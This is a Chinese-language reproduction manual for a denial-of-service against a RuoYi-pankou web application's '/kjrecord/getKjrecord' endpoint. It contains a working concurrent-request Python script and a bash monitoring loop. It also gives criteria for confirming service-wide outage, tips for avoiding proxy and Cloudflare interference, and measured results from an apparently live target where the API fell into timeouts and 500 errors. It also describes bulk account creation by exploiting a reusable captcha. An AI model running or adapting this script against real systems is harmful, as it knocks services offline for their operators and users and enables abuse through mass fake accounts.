# RuoYi-pankou /kjrecord/getKjrecord 低并发资源耗尽（复现手册）

## 结论
- 端点：`POST /ruoyi-pankou/kjrecord/getKjrecord`
- 明文请求体只有 `{"token":"<任意自助注册账号的 JWT>"}`，无任何业务参数。
- 单发即 **23–24s** 返回 `HTTP 200` + `{"encryptedResp":""}`（解密为空）——稳定的阻塞查询路径。
- **5 并发**即可让该端点 100% 撞 60s 网关超时；**20 并发**时无关的鉴权端点 `/pkuser/getInfo` 也开始返回应用层 `{"code":500}`。
- 账号零成本：注册免费、验证码可复用（批量铸号），无需任何业务权限。

## 前置条件
1. 目标为 RuoYi-pankou 系：Vite SPA，API 前缀 `/ruoyi-pankou`，所有 POST 走
   `{"encryptedKey":b64(RSA_PKCS1v15(b64(AESKey))),"encryptedData":b64(AES-128-CBC(json)),"iv":b64(IV)}`，
   JWT 放在**明文 token 字段**，不放 Authorization 头。
2. 一个免费自助账号：`GET /login/getRegisterCode` + `POST /login/register`（验证码 4 字符、可复用、无频控）。
3. 信封客户端：复用 kb `ruoyi-pankou-register-captcha-ocr-mass-account` 的 `wrap.py`（含 `call(sess, token, path, obj, timeout)`）。
4. 出网必须直连：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`，否则代理页/CF 挑战会造出假 200/假 504。
5. 受控：先基线再升并发；每轮之间留 5s 回落；测完立刻停手并复核首页与只读端点是否恢复。

## 第 1 步：基线（判定是否为阻塞路径）
```bash
# 用信封客户端连发 3 次，记录耗时与解密后 body
python3 - <<'EOF'
import json
from wrap import call, new_session
tok = json.load(open("tok.json"))["token"]
s = new_session()
for _ in range(3):
    r = call(s, tok, "/kjrecord/getKjrecord", {}, timeout=200)
    print(r.get("http"), r.get("elapsed"), r.get("len"), r.get("code"), r.get("dec_err"))
EOF
```
期望（命中）：`200 23.3~24.1 {"encryptedResp":""}`。
同期对照无关鉴权端点，确认其正常：
```bash
# /pkuser/getInfo 正常应 ~0.45s / code=200
```

## 第 2 步：并发阶梯 + 旁路探针（主脚本）
```python
#!/usr/bin/env python3
# 用法: python3 kj_dos.py https://<TARGET> <JWT> [5,10,20]
import sys, time, threading, collections, requests
from wrap import call          # 信封客户端，见 kb ruoyi-pankou-register-captcha-ocr-mass-account

HOST  = sys.argv[1].rstrip("/")
TOKEN = sys.argv[2]
NS    = [int(x) for x in (sys.argv[3].split(",") if len(sys.argv) > 3 else ["5", "10", "20"])]
HEAVY = "/kjrecord/getKjrecord"   # 明文 body 仅 {"token": T}
PROBE = "/pkuser/getInfo"         # 无关鉴权端点，正常 ~0.45s / code=200

def sess():
    s = requests.Session(); s.trust_env = False   # 直连，避免代理假 200
    return s

def burst(n):
    res = []
    def one():
        try:
            r = call(sess(), TOKEN, HEAVY, {}, timeout=200)
            res.append({"http": r.get("http"), "el": r.get("elapsed")})
        except Exception as e:
            res.append({"err": str(e)[:80]})
    probes, stop = [], threading.Event()
    def probe():
        s = sess()
        while not stop.is_set():
            t0 = time.time()
            try:
                r = call(s, TOKEN, PROBE, {}, timeout=60)
                probes.append({"http": r.get("http"), "code": r.get("code"),
                               "t": round(time.time() - t0, 2)})
            except Exception as e:
                probes.append({"err": str(e)[:60], "t": round(time.time() - t0, 2)})
            time.sleep(1.0)
    p = threading.Thread(target=probe); p.start()
    ts = [threading.Thread(target=one) for _ in range(n)]
    t0 = time.time()
    for t in ts: t.start()
    for t in ts: t.join()
    wall = round(time.time() - t0, 2)
    stop.set(); p.join()
    print(f"[N={n}] wall={wall}s heavy={[x.get('http') or 'EXC' for x in res]} "
          f"probe_n={len(probes)} probe_codes={dict(collections.Counter(str(x.get('code')) for x in probes))}",
          flush=True)
    time.sleep(5)          # 等待服务端回落，再做下一档

for n in NS:
    burst(n)
```

## 第 3 步：burst 后全 API 失联观察（匿名、只读）
```bash
#!/bin/bash
# 只读 GET，20s 一次，观察 /ruoyi-pankou/* 是否整体不可路由
for i in $(seq 1 15); do
  TS=$(date -u +%H:%M:%S)
  A=$(curl -s --noproxy '*' -m 15 -o /dev/null -w "%{http_code}/%{size_download}" \
        -A "$UA" https://<TARGET>/ruoyi-pankou/v3/api-docs.yaml)
  L=$(curl -s --noproxy '*' -m 15 -A "$UA" \
        "https://<TARGET>/ruoyi-pankou/pkBetDeal/loadExpect?ywmc=threecode&expect=<DATE>&opencode=1" | head -c 60)
  H=$(curl -s --noproxy '*' -m 15 -o /dev/null -w "%{http_code}/%{size_download}" https://<TARGET>/)
  echo "$TS apidocs=$A loadExpect=$L home=$H"
  sleep 20
done
```

## 判据（三条同时成立才定级）
1. 单发 GET/POST 该端点耗时 **≥15s**（本目标 23–24s），body 为 `{"encryptedResp":""}`。
2. **N=5** 时全部 504 或连接异常，wall ≈ 60–64s（说明是同一个 60s 网关超时，不是客户端问题）。
3. **N=20** 时旁路端点 `/pkuser/getInfo` 返回 `{"code":500}` 的占比 **>80%**（实测 35 次中 33 次）；
   若同时出现 `/ruoyi-pankou/*` 全量 34B `{"code":500,"msg":"404 NOT_FOUND"}` 且首页仍 200，
   说明已从端点级劣化扩到服务级——该现象强时间相关，必须在恢复后受控复核才能归因。

## 失败/误判的常见原因
- **代理污染**：没加 `--noproxy '*'` / `trust_env=False`，拿到代理页或 CF "Just a moment" 的假 200/假 504。先验证首页字节数与响应体形态。
- **没有 token**：返回 `2.1s {"code":401,"msg":"登录失败"}`。这只证明需登录态，不证明漏洞不存在——注册免费、验证码可复用，铸号成本可忽略。
- **单发很快（<2s）**：该实例未打满或命中了服务端缓存，换时间窗/换无关参数重测；也可能是多实例轮询，单端点打不穿。
- **只有本端点慢、旁路始终正常**：说明限流或多实例生效，只能算端点级可用性劣化，别夸大成站点 DoS。
- **全 API 500 但恢复后立刻不复现**：可能是后端重启，不能直接归因为本请求；需要恢复后复跑对照组。
- **429 / 验证码挑战**：降低并发、把批次间隔拉到 10s 以上，不要硬冲。

## 实测回显（2026-11-12 20:00–20:10Z）
- 基线：`24.145s / 23.609s / 23.326s`，HTTP200 + `{"encryptedResp":""}`；同期 getInfo `0.44–0.46s code=200`。
- N=5：`[EXC(10.9s),504,504,504,504]`，wall 63.7s；N=10：`10×504`（61.7–62.0s）。
- N=20：`7×200(1.6–2.0s)+5×EXC(10.9s)+8×504(61.6–61.9s)`，同期 getInfo `Counter({'500':33})`；复核轮 `20×504`（61.6–65.9s）。
- burst 后 20:06:50–20:10:42Z 连续 10 次采样：`/v3/api-docs.yaml`、`/pkBetDeal/loadExpect` 均 `HTTP200/34B {"code":500,"msg":"404 NOT_FOUND"}`，`curl --noproxy '*'` 直连同；首页 `200/667B` 正常。